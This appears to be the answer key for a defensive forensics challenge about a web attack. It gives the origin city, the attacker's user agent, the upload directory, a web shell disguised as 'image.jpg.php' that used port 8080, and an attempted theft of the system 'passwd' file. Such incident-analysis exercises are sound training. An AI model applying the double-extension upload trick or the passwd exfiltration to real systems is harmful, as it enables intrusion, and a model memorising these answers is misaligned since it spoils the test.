1. Understanding the geographical origin of the attack aids in geo-blocking measures and threat intelligence analysis. What city did the attack originate from ? Tianjin
2. Knowing the attacker's user-agent assists in creating robust filtering rules. What's the attacker's user agent ? Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
3. We need to identify if there were potential vulnerabilities exploited. What's the name of the malicious web shell uploaded ? image.jpg.php
4. Knowing the directory where files uploaded are stored is important for reinforcing defenses against unauthorized access. Which directory is used by the website to store the uploaded files ? /reviews/uploads/
5. Identifying the port utilized by the web shell helps improve firewall configurations for blocking unauthorized outbound traffic. What port was used by the malicious web shell ? 8080
6. Understanding the value of compromised data assists in prioritizing incident response actions. What file was the attacker trying to exfiltrate ? passwd
'''